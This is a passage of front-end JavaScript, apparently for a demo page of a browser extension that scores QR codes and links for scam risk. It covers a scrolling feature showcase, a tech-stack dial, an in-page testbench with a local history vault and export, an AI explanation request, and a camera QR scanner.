        return Math.max(0, Math.min(maxShift, centered));
      });
    }

    const updatePinnedFeatures = () => {
      if (!trackEl || !stickyEl || !viewportEl || !chaptersTrackEl || window.innerWidth <= 1024) {
        if (chaptersTrackEl) chaptersTrackEl.style.transform = "";
        return;
      }

      const trackRect = trackEl.getBoundingClientRect();
      const stickyTop = Number.parseFloat(getComputedStyle(stickyEl).top) || 74;
      const maxTravel = Math.max(1, trackEl.offsetHeight - stickyEl.offsetHeight);
      const scrolledInside = stickyTop - trackRect.top;
      const progress = Math.max(0, Math.min(1, scrolledInside / maxTravel));
      const slideT = Math.max(0, Math.min(1, progress / SCROLL_ACTIVE_SPAN));

      const targets = measureTargets();
      const scaled = slideT * (chapters.length - 1);
      const low = Math.floor(scaled);
      const high = Math.min(chapters.length - 1, low + 1);
      const frac = scaled - low;
      const shiftY = targets[low] + (targets[high] - targets[low]) * frac;

      chaptersTrackEl.style.transform = `translate3d(0, ${(-shiftY).toFixed(1)}px, 0)`;

      const activeIdx = Math.min(chapters.length - 1, Math.max(0, Math.round(scaled)));
      setFeatureScene(activeIdx);
    };

    chapters.forEach((ch, idx) => {
      ch.addEventListener("click", () => {
        if (trackEl && stickyEl && window.innerWidth > 1024) {
          const stickyTop = Number.parseFloat(getComputedStyle(stickyEl).top) || 74;
          const trackAbsTop = trackEl.getBoundingClientRect().top + (window.scrollY || window.pageYOffset || 0);
          const maxTravel = Math.max(1, trackEl.offsetHeight - stickyEl.offsetHeight);
          const targetP = (idx / Math.max(1, chapters.length - 1)) * SCROLL_ACTIVE_SPAN;
          const targetScrollY = trackAbsTop - stickyTop + targetP * maxTravel;
          window.scrollTo({
            top: Math.max(0, targetScrollY),
            behavior: REDUCED_MOTION ? "auto" : "smooth",
          });
        }
        setFeatureScene(idx);
      });
    });

    window.addEventListener("scroll", updatePinnedFeatures, { passive: true });
    window.addEventListener("resize", updatePinnedFeatures, { passive: true });
    state.activeFeatureIdx = -1;
    setFeatureScene(0);
    updatePinnedFeatures();
  }

  /* ==========================================================================
     4. TINYPOD-INSPIRED TECH STACK TACTILE WHEEL DIAL
     ========================================================================== */
  const TECH_LAYERS = [
    {
      tag: "Layer 01",
      shortTitle: "Manifest V3",
      badge: "LAYER 01 \u2022 EXTENSION RUNTIME",
      file: "manifest.json + content.js",
      title: "Manifest V3 Service Worker Architecture",
      desc: "Runs content.js DOM observers and an event-driven background service worker with isolated Shadow DOM alert cards across Chromium browsers.",
      specs: [
        ["Runtime", "Chromium Manifest V3 (ES Modules)"],
        ["Targets", "Chrome, Brave, Edge, Arc, Opera, Vivaldi"],
        ["DOM Scanner", "MutationObserver + Viewport Intersection"],
        ["Popup & Scanner", "popup.js + dedicated scanner.js"],
      ],
    },
    {
      tag: "Layer 02",
      shortTitle: "QR Engine",
      badge: "LAYER 02 \u2022 DUAL QR DECODER",
      file: "BarcodeDetector + jsQR",
      title: "Native Hardware + Pure-JS Fallback Decoding",
      desc: "Pairs Chromium's native BarcodeDetector API with pure-JS jsQR fallback, 16px white quiet-zone padding, and color inversion for light-on-dark QRs.",
      specs: [
        ["Primary Engine", "Native BarcodeDetector API"],
        ["Fallback Engine", "Local jsQR (zero external calls)"],
        ["Preprocessing", "16px quiet-zone + auto color invert"],
        ["Inputs", "<img>, <canvas>, SVG, Webcam & Uploads"],
      ],
    },
    {
      tag: "Layer 03",
      shortTitle: "ML v3.0",
      badge: "LAYER 03 \u2022 FEATURE SCORING",
      file: "TabScan-ML-v3.0 Engine",
      title: "25+ Feature Logistic Risk & Spoof Scoring",
      desc: "Extracts 25+ structural URL, Punycode/IDN, homograph, UPI/Wi-Fi payload, and high-risk TLD features on-device to output an immediate 0\u2013100 trust score.",
      specs: [
        ["Score Output", "0\u201344 Unsafe \u2022 45\u201375 Suspicious \u2022 76\u2013100 Safe"],
        ["Spoof Detection", "Levenshtein & homograph brand checks"],
        ["Payloads", "URL, UPI://, WIFI:, TEL:, SMS:, GEO:, VCARD"],
        ["Execution", "100% deterministic in-browser inference"],
      ],
    },
    {
      tag: "Layer 04",
      shortTitle: "Looping ML",
      badge: "LAYER 04 \u2022 LOOPING FEEDBACK ML",
      file: "tabscan_ml_model_v1 + patterns_v1",
      title: "Looping Feedback ML Model & Pattern Memory",
      desc: "Every scan and user label updates online logistic weights in tabscan_ml_model_v1 while caching up to 600 token Jaccard scam templates in tabscan_patterns_v1.",
      specs: [
        ["Online Weights", "Incremental SGD updates (tabscan_ml_model_v1)"],
        ["Pattern Cache", "Up to 600 Jaccard templates (patterns_v1)"],
        ["User Signal", "It's a Scam / It's Safe + allowlist_v1"],
        ["Decay & Boost", "Re-scores new burner URLs dynamically"],
      ],
    },
    {
      tag: "Layer 05",
      shortTitle: "Live Intel",
      badge: "LAYER 05 \u2022 OPTIONAL CLOUD INTEL",
      file: "URLhaus + /api/explain (NVIDIA NIM)",
      title: "Optional Redirect Tracing & NVIDIA AI Summaries",
      desc: "Unwraps bit.ly/tinyurl redirect chains, queries public URLhaus malware feeds on toggle, and calls NVIDIA NIM via /api/explain to translate technical clues.",
      specs: [
        ["Short Links", "Multi-hop Location/META redirect unwrapper"],
        ["Threat Feed", "Optional URLhaus host/URL lookup"],
        ["AI Endpoint", "POST /api/explain (NVIDIA NIM proxy)"],
        ["Fail-Safe", "Offline rule-based plain-English synthesizer"],
      ],
    },
    {
      tag: "Layer 06",
      shortTitle: "Vault + ZIP",
      badge: "LAYER 06 \u2022 LOCAL STORAGE & EXPORT",
      file: "IndexedDB + CRC32 Archive",
      title: "500 MB IndexedDB Vault & Stored ZIP Builder",
      desc: "Persists scan records, ML state, and thumbnails up to 500 MB locally using IndexedDB + chrome.storage, with a built-in zero-dependency CRC32 .ZIP exporter.",
      specs: [
        ["Vault Capacity", "500 MB IndexedDB + local fallback"],
        ["ZIP Exporter", "Built-in CRC32 + Stored ZIP binary writer"],
        ["Bundle Contents", "history.json, history.csv & evidence"],
        ["Zero Telemetry", "No analytics servers or tracking SDKs"],
      ],
    },
  ];

  function initTechDial() {
    const shell = $("tech-dial-shell");
    const nodesWrap = $("tech-dial-nodes");
    const ring = $("tech-dial-ring");
    if (!shell || !nodesWrap || !ring) return;

    const nodes = Array.from(nodesWrap.querySelectorAll(".dial-node"));
    const count = nodes.length;
    const stepDeg = 360 / count;
    let currentIdx = 0;
    let currentRot = -stepDeg / 2; // -30deg centers the 60deg lime wedge behind node 0 at 12 o'clock
    let wheelAccum = 0;
    let lastWheelAt = 0;

    function layoutDialNodes() {
      const size = shell.clientWidth || 310;
      const half = size * 0.5;
      const radius = size * (122 / 310);
      nodes.forEach((node, idx) => {
        const deg = idx * stepDeg - 90;
        const rad = (deg * Math.PI) / 180;
        const x = half + Math.cos(rad) * radius;
        const y = half + Math.sin(rad) * radius;
        node.style.left = `${x.toFixed(1)}px`;
        node.style.top = `${y.toFixed(1)}px`;
      });
    }

    nodes.forEach((node, idx) => {
      node.addEventListener("click", () => selectTechLayer(idx));
    });
    layoutDialNodes();
    window.addEventListener("resize", layoutDialNodes, { passive: true });

    function selectTechLayer(idx, forcedDir = 0) {
      const nextIdx = ((idx % count) + count) % count;
      let stepDelta = forcedDir;
      if (!stepDelta) {
        stepDelta = nextIdx - currentIdx;
        if (stepDelta > count / 2) stepDelta -= count;
        if (stepDelta < -count / 2) stepDelta += count;
      }

      currentIdx = nextIdx;
      state.activeTechIdx = nextIdx;
      currentRot += stepDelta * stepDeg;

      const layer = TECH_LAYERS[nextIdx];
      nodes.forEach((n, i) => n.classList.toggle("is-active", i === nextIdx));
      ring.style.setProperty("--dial-rot", `${currentRot}deg`);

      $("dial-center-tag").textContent = layer.tag;
      $("dial-center-title").textContent = layer.shortTitle;
      $("tech-layer-badge").textContent = layer.badge;
      $("tech-layer-file").textContent = layer.file;
      $("tech-detail-title").textContent = layer.title;
      $("tech-detail-desc").textContent = layer.desc;

      $("tech-specs-grid").innerHTML = layer.specs
        .map(
          ([label, val]) =>
            `<div class="tech-spec-box"><span>${escapeHtml(label)}</span><strong>${escapeHtml(val)}</strong></div>`,
        )
        .join("");
    }

    $("dial-prev-btn")?.addEventListener("click", () => selectTechLayer(currentIdx - 1, -1));
    $("dial-next-btn")?.addEventListener("click", () => selectTechLayer(currentIdx + 1, 1));

    let dialTouchX = null;
    shell.addEventListener("pointerdown", (e) => {
      if (e.target.closest(".dial-node")) return;
      dialTouchX = e.clientX;
    });
    shell.addEventListener("pointerup", (e) => {
      if (dialTouchX === null) return;
      const dx = e.clientX - dialTouchX;
      dialTouchX = null;
      if (Math.abs(dx) >= 28) {
        const dir = dx < 0 ? 1 : -1;
        selectTechLayer(currentIdx + dir, dir);
      }
    });

    shell.addEventListener(
      "wheel",
      (e) => {
        const rawDelta = Math.abs(e.deltaX) > Math.abs(e.deltaY) ? e.deltaX : e.deltaY;
        if (Math.abs(rawDelta) < 2) return;
        e.preventDefault();
        const now = performance.now();
        if (now - lastWheelAt > 260) wheelAccum = 0;
        lastWheelAt = now;
        wheelAccum += rawDelta;
        if (Math.abs(wheelAccum) >= 24) {
          const dir = wheelAccum > 0 ? 1 : -1;
          wheelAccum = 0;
          selectTechLayer(currentIdx + dir, dir);
        }
      },
      { passive: false },
    );

    ring.style.setProperty("--dial-rot", `${currentRot}deg`);
    selectTechLayer(0, 0);
  }

  /* ==========================================================================
     5. INTEGRATED LIVE TESTBENCH (Real TabScanEngine + TabScanQrLibs)
     ========================================================================== */
  function saveDemoState() {
    try {
      localStorage.setItem(
        STORAGE_KEY,
        JSON.stringify({
          onlineModel: state.onlineModel,
          patterns: state.patterns.slice(0, 60),
          allowlistDomains: state.allowlistDomains.slice(0, 40),
          history: state.history.slice(0, 30),
        }),
      );
    } catch {
      // Ignore private browsing storage restrictions.
    }
  }

  function seedTestbenchState(forceReset = false) {
    if (!Engine) return;
    if (!forceReset) {
      try {
        const raw = localStorage.getItem(STORAGE_KEY);
        if (raw) {
          const parsed = JSON.parse(raw);
          if (parsed?.onlineModel && Array.isArray(parsed?.history) && parsed.history.length > 0) {
            state.onlineModel = parsed.onlineModel;
            state.patterns = Array.isArray(parsed.patterns) ? parsed.patterns : [];
            state.allowlistDomains = Array.isArray(parsed.allowlistDomains) ? parsed.allowlistDomains : [];
            state.history = parsed.history;
            return;
          }
        }
      } catch {
        // Fall through to clean seed.
      }
    }

    state.onlineModel = Engine.createEmptyOnlineModel();
    state.patterns = [];
    state.allowlistDomains = [];
    state.history = [];

    const seeds = [
      { source: "qr", rawContent: PRESETS["chatgpt-qr"].payload, anchorText: "" },
      { source: "link", rawContent: PRESETS["paypal-spoof"].payload, anchorText: PRESETS["paypal-spoof"].anchor },
      { source: "qr", rawContent: PRESETS["upi-scam"].payload, anchorText: "" },
      { source: "qr", rawContent: PRESETS["wifi-open"].payload, anchorText: "" },
      { source: "link", rawContent: PRESETS["safe-google"].payload, anchorText: "Google Search" },
    ];

    for (const item of seeds) {
      const base = Engine.analyzeScan(
        { ...item, allowlistDomains: state.allowlistDomains },
        state.onlineModel,
      );
      const looped = Engine.applyLoopingFeedback(
        base,
        state.patterns,
        state.allowlistDomains,
        state.onlineModel,
      );
      state.patterns = looped.updatedPatterns;
      state.onlineModel = looped.updatedModel;
      state.history.push({ ...looped.analysis, lastSeenAt: Date.now() });
    }
    saveDemoState();
  }

  function updateLoopStatusChip() {
    const chip = $("tb-loop-chip");
    if (!chip) return;
    chip.textContent = `Looping ML: ${state.onlineModel.totalObserved || 0} scans \u2022 ${state.patterns.length} patterns`;
  }

  function recordAndAnalyze(input) {
    if (!Engine) return null;
    const base = Engine.analyzeScan(
      { ...input, allowlistDomains: state.allowlistDomains },
      state.onlineModel,
    );
    const looped = Engine.applyLoopingFeedback(
      base,
      state.patterns,
      state.allowlistDomains,
      state.onlineModel,
    );
    state.patterns = looped.updatedPatterns;
    state.onlineModel = looped.updatedModel;

    const stamped = { ...looped.analysis, lastSeenAt: Date.now() };
    const dupIdx = state.history.findIndex(
      (item) => item.rawContent === stamped.rawContent && item.source === stamped.source,
    );
    if (dupIdx >= 0) state.history.splice(dupIdx, 1);
    state.history.unshift(stamped);
    if (state.history.length > 40) state.history.length = 40;

    saveDemoState();
    updateLoopStatusChip();
    renderVaultReplica();
    return stamped;
  }

  function switchTestbenchTab(tabKey) {
    document.querySelectorAll("[data-tb-tab]").forEach((btn) => {
      const active = btn.dataset.tbTab === tabKey;
      btn.classList.toggle("is-active", active);
      btn.setAttribute("aria-selected", String(active));
    });
    document.querySelectorAll("[data-tb-pane]").forEach((pane) => {
      pane.hidden = pane.dataset.tbPane !== tabKey;
    });
  }

  function setSandboxMode(mode) {
    state.sandboxMode = mode;
    $("tb-mode-qr")?.classList.toggle("is-active", mode === "qr");
    $("tb-mode-link")?.classList.toggle("is-active", mode === "link");
  }

  let explainReqSeq = 0;
  let autoExplainTimer = null;

  function buildExplainPrompt(analysis) {
    const verdictWord = verdictLabel(analysis.verdict);
    const topFindings = (analysis.reasons || [])
      .slice(0, 3)
      .map((r) => `${r.title}: ${r.detail}`)
      .join(" | ");
    return [
      `Source: ${analysis.source === "qr" ? "QR Code" : "Web Link"}`,
      `Verdict: ${verdictWord} (Safety Score: ${analysis.score}/100${analysis.mlAssessment ? `, ML Risk: ${analysis.mlAssessment.scamProbability}%` : ""})`,
      `Payload Type: ${analysis.payload?.label || "URL"}`,
      `Content: ${String(analysis.rawContent || "").slice(0, 320)}`,
      analysis.resolvedUrl && analysis.resolvedUrl !== analysis.payload?.url
        ? `Redirects To: ${analysis.resolvedUrl.slice(0, 220)}`
        : "",
      analysis.repeatScamMatch?.matched ? `Past Scam Match: ${analysis.repeatScamMatch.explanation}` : "",
      topFindings ? `Detected Findings: ${topFindings}` : "Detected Findings: Clean profile",
      "",
      "Explain in 1 to 2 simple, everyday sentences what this opens and whether it is safe, suspicious, or unsafe.",
    ]
      .filter(Boolean)
      .join("\n");
  }

  async function requestNvidiaExplanation(analysis, { immediate = false } = {}) {
    if (!analysis || !Engine) return;
    const summaryEl = $("tb-ai-summary");
    const badgeEl = $("tb-ai-badge");
    const btn = $("tb-explain-btn");
    if (!summaryEl) return;

    const seq = ++explainReqSeq;
    const fallback = Engine.localSimpleSummary(analysis);
    const selectedModel = $("tb-nvidia-model")?.value || LINKED_NVIDIA_MODELS[0].id;
    const customKey = ($("tb-nvidia-key")?.value || "").trim();

    if (immediate) {
      summaryEl.textContent = fallback;
    }
    if (badgeEl) badgeEl.textContent = "NVIDIA AI thinking...";
    if (btn && immediate) {
      btn.disabled = true;
      btn.textContent = "Thinking...";
    }

    try {
      const res = await fetch("/api/explain", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          model: selectedModel,
          apiKey: customKey || undefined,
          prompt: buildExplainPrompt(analysis),
        }),
      });
      if (seq !== explainReqSeq) return;

      if (res.ok) {
        const data = await res.json();
        if (seq !== explainReqSeq) return;
        if (data?.ok && data.summary) {
          summaryEl.textContent = data.summary;
          if (badgeEl) {
            const shortModel = (data.model || selectedModel).split("/").pop();
            badgeEl.textContent = `NVIDIA AI \u2022 ${shortModel}`;
          }
          return;
        }
      }

      if (customKey) {
        const direct = await Engine.summarizeScan(analysis, { apiKey: customKey, model: selectedModel });
        if (seq !== explainReqSeq) return;
        summaryEl.textContent = direct.summary;
        if (badgeEl) {
          badgeEl.textContent = direct.provider === "nvidia_ai" ? "NVIDIA AI" : "Local Summary";
        }
        return;
      }

      summaryEl.textContent = fallback;
      if (badgeEl) badgeEl.textContent = "Local Summary";
    } catch {
      if (seq !== explainReqSeq) return;
      summaryEl.textContent = fallback;
      if (badgeEl) badgeEl.textContent = "Local Summary";
    } finally {
      if (seq === explainReqSeq && btn) {
        btn.disabled = false;
        btn.textContent = "Explain Simply";
      }
    }
  }

  function renderAnalysisOutput(analysis) {
    if (!analysis || !Engine) return;
    state.currentAnalysis = analysis;

    const qrCard = $("tb-qr-preview-card");
    const qrCanvas = $("tb-qr-canvas");
    if (qrCard && qrCanvas) {
      qrCard.hidden = state.sandboxMode !== "qr";
      if (state.sandboxMode === "qr" && QrLibs?.qrToCanvas) {
        QrLibs.qrToCanvas(qrCanvas, analysis.rawContent || "https://www.google.com/", 124);
      }
    }

    const badge = $("tb-verdict-badge");
    badge.className = `verdict-pill ${analysis.verdict}`;
    badge.textContent = verdictLabel(analysis.verdict);

    $("tb-headline").textContent = analysis.headline;
    $("tb-score-num").textContent = `${analysis.score} / 100`;
    $("tb-target-url").textContent = analysis.resolvedUrl || analysis.displayTarget || analysis.rawContent;

    const ml = analysis.mlAssessment || {
      modelVersion: Engine.MODEL_VERSION,
      scamProbability: Math.max(4, 100 - analysis.score),
      confidence: "High",
    };
    const prob = Math.min(100, Math.max(0, Math.round(ml.scamProbability)));
    const confText = typeof ml.confidence === "number" ? `${ml.confidence}% confidence` : (ml.confidence || "High confidence");
    $("tb-model-ver").textContent = ml.modelVersion || Engine.MODEL_VERSION;
    $("tb-ml-prob").textContent = `${prob}%`;
    $("tb-ml-conf").textContent = confText;

    const fill = $("tb-risk-fill");
    fill.style.width = `${prob}%`;
    fill.className = `risk-fill ${analysis.verdict}`;

    const fields = Object.entries(analysis.payload?.fields || {});
    $("tb-decoded-list").innerHTML = fields.length
      ? fields
          .map(
            ([k, v]) =>
              `<div class="decoded-row"><span>${escapeHtml(k)}</span><code>${escapeHtml(v)}</code></div>`,
          )
          .join("")
      : `<div class="decoded-row"><span>Payload Type</span><code>${escapeHtml(analysis.payload?.label || "URL")}</code></div>`;

    const reasonsEl = $("tb-reasons-list");
    reasonsEl.innerHTML = analysis.reasons?.length
      ? analysis.reasons
          .map(
            (r) =>
              `<li class="reason-item sev-${escapeHtml(r.severity || "medium")}"><strong>${escapeHtml(r.title)}</strong><span>${escapeHtml(r.detail)}</span></li>`,
          )
          .join("")
      : `<li class="reason-item sev-safe"><strong>Clean signal profile</strong><span>Passed all TabScan-ML-v3.0 lexical, hosting, and transport checks.</span></li>`;

    $("tb-ai-summary").textContent = Engine.localSimpleSummary(analysis);
    if ($("tb-ai-badge")) $("tb-ai-badge").textContent = "NVIDIA AI...";

    const openBtn = $("tb-open-btn");
    if (openBtn) openBtn.disabled = !getOpenableTarget(analysis);

    if (autoExplainTimer) window.clearTimeout(autoExplainTimer);
    autoExplainTimer = window.setTimeout(() => {
      requestNvidiaExplanation(analysis, { immediate: false });
    }, 140);
  }

  function runTestbenchAnalysis() {
    const payloadInput = $("tb-payload-input");
    if (!payloadInput || !Engine) return;
    const raw = (payloadInput.value || "").trim();
    if (!raw) return;
    const anchorText = ($("tb-anchor-input")?.value || "").trim();
    const analysis = recordAndAnalyze({
      source: state.sandboxMode,
      rawContent: raw,
      anchorText,
    });
    renderAnalysisOutput(analysis);
  }

  function renderVaultReplica() {
    const listEl = $("vault-history-list");
    if (!listEl) return;

    const all = state.history;
    const safeList = all.filter((x) => x.verdict === "safe");
    const cautionList = all.filter((x) => x.verdict === "caution");
    const dangerList = all.filter((x) => x.verdict === "dangerous");

    $("vault-count-all").textContent = String(all.length);
    $("vault-count-safe").textContent = String(safeList.length);
    $("vault-count-caution").textContent = String(cautionList.length);
    $("vault-count-dangerous").textContent = String(dangerList.length);

    document.querySelectorAll("[data-verdict-filter]").forEach((btn) => {
      btn.classList.toggle("is-active", btn.dataset.verdictFilter === state.vaultFilter);
    });

    const q = state.vaultSearch.trim().toLowerCase();
    const filtered = all.filter((item) => {
      if (state.vaultFilter !== "all" && item.verdict !== state.vaultFilter) return false;
      if (q) {
        const hay = `${item.rawContent} ${item.displayTarget} ${item.headline}`.toLowerCase();
        if (!hay.includes(q)) return false;
      }
      return true;
    });

    if (!filtered.length) {
      listEl.innerHTML = `<div style="padding:20px;text-align:center;color:var(--muted);font-size:0.86rem;">No scanned records match this filter.</div>`;
      return;
    }

    listEl.innerHTML = filtered
      .slice(0, 16)
      .map((item, idx) => {
        const openable = Boolean(getOpenableTarget(item));
        const kind = item.source === "qr" ? "QR" : "LINK";
        return `
          <div class="history-row">
            <div class="history-row-meta">
              <div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap;">
                <span class="verdict-pill ${escapeHtml(item.verdict)}">${escapeHtml(verdictLabel(item.verdict))} &bull; ${item.score}</span>
                <span class="mono" style="font-size:0.68rem;color:var(--muted);">${kind}</span>
                <strong style="font-size:0.86rem;">${escapeHtml(item.headline)}</strong>
              </div>
              <div class="history-row-url">${escapeHtml(item.displayTarget || item.rawContent)}</div>
            </div>
            <button type="button" class="tb-btn lime" data-vault-open-idx="${idx}" ${openable ? "" : "disabled"}>Open</button>
          </div>
        `;
      })
      .join("");

    listEl.querySelectorAll("[data-vault-open-idx]").forEach((btn) => {
      btn.addEventListener("click", () => {
        const item = filtered[Number(btn.dataset.vaultOpenIdx)];
        if (item) openTargetSafely(item);
      });
    });
  }

  function initTestbench() {
    if (!Engine || !$("tb-payload-input")) return;

    seedTestbenchState(false);
    updateLoopStatusChip();
    renderVaultReplica();

    const modelSel = $("tb-nvidia-model");
    if (modelSel) {
      modelSel.innerHTML = LINKED_NVIDIA_MODELS.map(
        (m) => `<option value="${escapeHtml(m.id)}">${escapeHtml(m.label)}</option>`,
      ).join("");
      modelSel.addEventListener("change", () => {
        if (state.currentAnalysis) {
          requestNvidiaExplanation(state.currentAnalysis, { immediate: true });
        }
      });
    }

    document.querySelectorAll("[data-tb-tab]").forEach((btn) => {
      btn.addEventListener("click", () => switchTestbenchTab(btn.dataset.tbTab));
    });

    $("tb-mode-qr")?.addEventListener("click", () => {
      setSandboxMode("qr");
      runTestbenchAnalysis();
    });
    $("tb-mode-link")?.addEventListener("click", () => {
      setSandboxMode("link");
      runTestbenchAnalysis();
    });

    document.querySelectorAll("[data-preset]").forEach((btn) => {
      btn.addEventListener("click", () => {
        const preset = PRESETS[btn.dataset.preset];
        if (!preset) return;
        setSandboxMode(preset.mode);
        $("tb-payload-input").value = preset.payload;
        $("tb-anchor-input").value = preset.anchor || "";
        runTestbenchAnalysis();
      });
    });

    $("tb-analyze-btn")?.addEventListener("click", runTestbenchAnalysis);
    $("tb-reset-btn")?.addEventListener("click", () => {
      const def = PRESETS["chatgpt-qr"];
      setSandboxMode(def.mode);
      $("tb-payload-input").value = def.payload;
      $("tb-anchor-input").value = "";
      runTestbenchAnalysis();
    });

    $("tb-open-btn")?.addEventListener("click", () => {
      if (state.currentAnalysis) openTargetSafely(state.currentAnalysis);
    });

    $("tb-scam-btn")?.addEventListener("click", () => {
      if (!state.currentAnalysis) return;
      const res = Engine.applyUserFeedback(
        state.currentAnalysis,
        "confirmed_scam",
        state.patterns,
        state.onlineModel,
      );
      state.patterns = res.updatedPatterns;
      state.onlineModel = res.updatedModel;
      const idx = state.history.findIndex((h) => h.rawContent === res.updatedAnalysis.rawContent);
      if (idx >= 0) state.history[idx] = res.updatedAnalysis;
      saveDemoState();
      updateLoopStatusChip();
      renderAnalysisOutput(res.updatedAnalysis);
      renderVaultReplica();
      $("tb-loop-feedback-msg").textContent = "Saved! TabScan will watch out for similar scam tricks automatically.";
    });

    $("tb-safe-btn")?.addEventListener("click", () => {
      if (!state.currentAnalysis) return;
      const res = Engine.applyUserFeedback(
        state.currentAnalysis,
        "false_positive",
        state.patterns,
        state.onlineModel,
      );
      state.patterns = res.updatedPatterns;
      state.onlineModel = res.updatedModel;
      let host = "";
      try {
        host = new URL(res.updatedAnalysis.resolvedUrl || res.updatedAnalysis.payload?.url || "").hostname;
      } catch {
        host = "";
      }
      if (host && !state.allowlistDomains.includes(host)) {
        state.allowlistDomains.push(host);
      }
      const idx = state.history.findIndex((h) => h.rawContent === res.updatedAnalysis.rawContent);
      if (idx >= 0) state.history[idx] = res.updatedAnalysis;
      saveDemoState();
      updateLoopStatusChip();
      renderAnalysisOutput(res.updatedAnalysis);
      renderVaultReplica();
      $("tb-loop-feedback-msg").textContent = host
        ? `Marked safe — "${host}" added to your trusted sites.`
        : "Marked safe and updated TabScan's safe memory.";
    });

    $("tb-explain-btn")?.addEventListener("click", () => {
      if (!state.currentAnalysis) return;
      requestNvidiaExplanation(state.currentAnalysis, { immediate: true });
    });

    // Vault tab controls
    document.querySelectorAll("[data-verdict-filter]").forEach((btn) => {
      btn.addEventListener("click", () => {
        state.vaultFilter = btn.dataset.verdictFilter || "all";
        renderVaultReplica();
      });
    });

    $("vault-search-input")?.addEventListener("input", (e) => {
      state.vaultSearch = e.target.value || "";
      renderVaultReplica();
    });

    $("vault-export-zip-btn")?.addEventListener("click", () => {
      const zipBytes = Engine.buildVaultZip({
        history: state.history,
        patterns: state.patterns,
        storageStatus: { engine: "IndexedDB Local Vault (Demo)", usedEntries: state.history.length },
        mlModel: state.onlineModel,
      });
      downloadBlob(new Blob([zipBytes], { type: "application/zip" }), "tabscan-vault-export.zip");
    });

    $("vault-export-json-btn")?.addEventListener("click", () => {
      const json = JSON.stringify(
        {
          exportedAt: new Date().toISOString(),
          modelVersion: Engine.MODEL_VERSION,
          onlineModel: state.onlineModel,
          patterns: state.patterns,
          history: state.history,
        },
        null,
        2,
      );
      downloadBlob(new Blob([json], { type: "application/json" }), "tabscan-vault-export.json");
    });

    $("vault-clear-btn")?.addEventListener("click", () => {
      seedTestbenchState(true);
      updateLoopStatusChip();
      renderVaultReplica();
      runTestbenchAnalysis();
    });

    // Camera & Photo QR Scanner
    initCameraTab();

    // Run initial analysis
    runTestbenchAnalysis();
  }

  function initCameraTab() {
    const video = $("cam-video");
    const canvas = $("cam-canvas");
    if (!video || !canvas || !QrLibs) return;
    const ctx = canvas.getContext("2d", { willReadFrequently: true });

    async function decodeDual(w, h) {
      if ("BarcodeDetector" in window) {
        try {
          if (!state.camDetector) {
            state.camDetector = new window.BarcodeDetector({ formats: ["qr_code"] });
          }
          const codes = await state.camDetector.detect(canvas);
          if (codes?.length && codes[0].rawValue) return codes[0].rawValue;
        } catch {
          // Fallback to jsQR below.
        }
      }
      const imgData = ctx.getImageData(0, 0, w, h);
      return QrLibs.decodeQrRgba(imgData.data, w, h, { inversionAttempts: "attemptBoth" });
    }

    function renderCamRecent() {
      const wrap = $("cam-recent-list");
      if (!wrap) return;
      if (!state.camRecent.length) {
        wrap.innerHTML = `<div style="font-size:0.8rem;color:var(--muted);">Decoded QR results appear here with one-click Open.</div>`;
        return;
      }
      wrap.innerHTML = state.camRecent
        .map((item, idx) => {
          const openable = Boolean(getOpenableTarget(item));
          return `
            <div class="history-row" style="padding:8px 10px;">
              <div class="history-row-meta">
                <span class="verdict-pill ${escapeHtml(item.verdict)}">${escapeHtml(verdictLabel(item.verdict))}</span>
                <div class="history-row-url">${escapeHtml(item.displayTarget || item.rawContent)}</div>
              </div>
              <button type="button" class="tb-btn lime" style="padding:5px 11px;font-size:0.72rem;" data-cam-open="${idx}" ${openable ? "" : "disabled"}>Open</button>
            </div>
          `;
        })
        .join("");
      wrap.querySelectorAll("[data-cam-open]").forEach((btn) => {
        btn.addEventListener("click", () => {
          const item = state.camRecent[Number(btn.dataset.camOpen)];
          if (item) openTargetSafely(item);
        });
      });
    }

    function handleDecoded(raw) {
      const now = Date.now();
      if (!raw || (raw === state.camLastRaw && now - state.camLastScanAt < 2500)) return;
      state.camLastRaw = raw;
      state.camLastScanAt = now;

      const analysis = recordAndAnalyze({ source: "qr", rawContent: raw });
      if (!analysis) return;
      state.currentCamAnalysis = analysis;
      state.camRecent = [analysis, ...state.camRecent.filter((x) => x.rawContent !== raw)].slice(0, 6);

      const badge = $("cam-verdict-badge");
      badge.className = `verdict-pill ${analysis.verdict}`;
      badge.textContent = verdictLabel(analysis.verdict);
      $("cam-score").textContent = `${analysis.score} / 100`;
      $("cam-headline").textContent = analysis.headline;
      $("cam-target").textContent = analysis.resolvedUrl || analysis.displayTarget || analysis.rawContent;
      $("cam-open-btn").disabled = !getOpenableTarget(analysis);
      $("cam-status-pill").textContent = `Scanned: ${verdictLabel(analysis.verdict)}`;

      const reasonsHtml = (analysis.reasons || []).length
        ? analysis.reasons
            .slice(0, 4)
            .map(
              (r) =>
                `<li class="reason-item sev-${escapeHtml(r.severity || "medium")}"><strong>${escapeHtml(r.title)}</strong><span>${escapeHtml(r.detail)}</span></li>`,
            )
            .join("")
        : `<li class="reason-item sev-safe"><strong>Clean QR payload</strong><span>Passed TabScan-ML-v3.0 checks.</span></li>`;
      const fieldItems = Object.entries(analysis.payload?.fields || {})
        .slice(0, 8)
        .map(
          ([k, v]) =>
            `<li class="reason-item sev-safe"><strong>${escapeHtml(k)}</strong><span>${escapeHtml(String(v))}</span></li>`,
        )
        .join("");
      $("cam-reasons").innerHTML = `${fieldItems}${reasonsHtml}`;

      renderCamRecent();
    }

    function stopCam() {
      if (state.camTimer) {
        window.clearInterval(state.camTimer);
        state.camTimer = null;
      }
      if (state.camStream) {
        state.camStream.getTracks().forEach((t) => t.stop());
        state.camStream = null;
      }
      video.srcObject = null;
      $("cam-placeholder").hidden = false;
      $("cam-start-btn").disabled = false;
      $("cam-stop-btn").disabled = true;
      $("cam-status-pill").textContent = "Stopped";
    }

    $("cam-start-btn")?.addEventListener("click", async () => {
      if (!navigator.mediaDevices?.getUserMedia) {
        $("cam-status-pill").textContent = "Camera unavailable — use Upload QR Photo";
        return;
      }
      try {
        const stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: "environment", width: { ideal: 960 } },
          audio: false,
        });
        state.camStream = stream;
        video.srcObject = stream;
        await video.play();
        $("cam-placeholder").hidden = true;
        $("cam-start-btn").disabled = true;
        $("cam-stop-btn").disabled = false;
        $("cam-status-pill").textContent = "Scanning live video...";

        state.camTimer = window.setInterval(async () => {
          if (!video.videoWidth || !video.videoHeight) return;
          const scale = Math.min(1, 720 / Math.max(video.videoWidth, video.videoHeight));
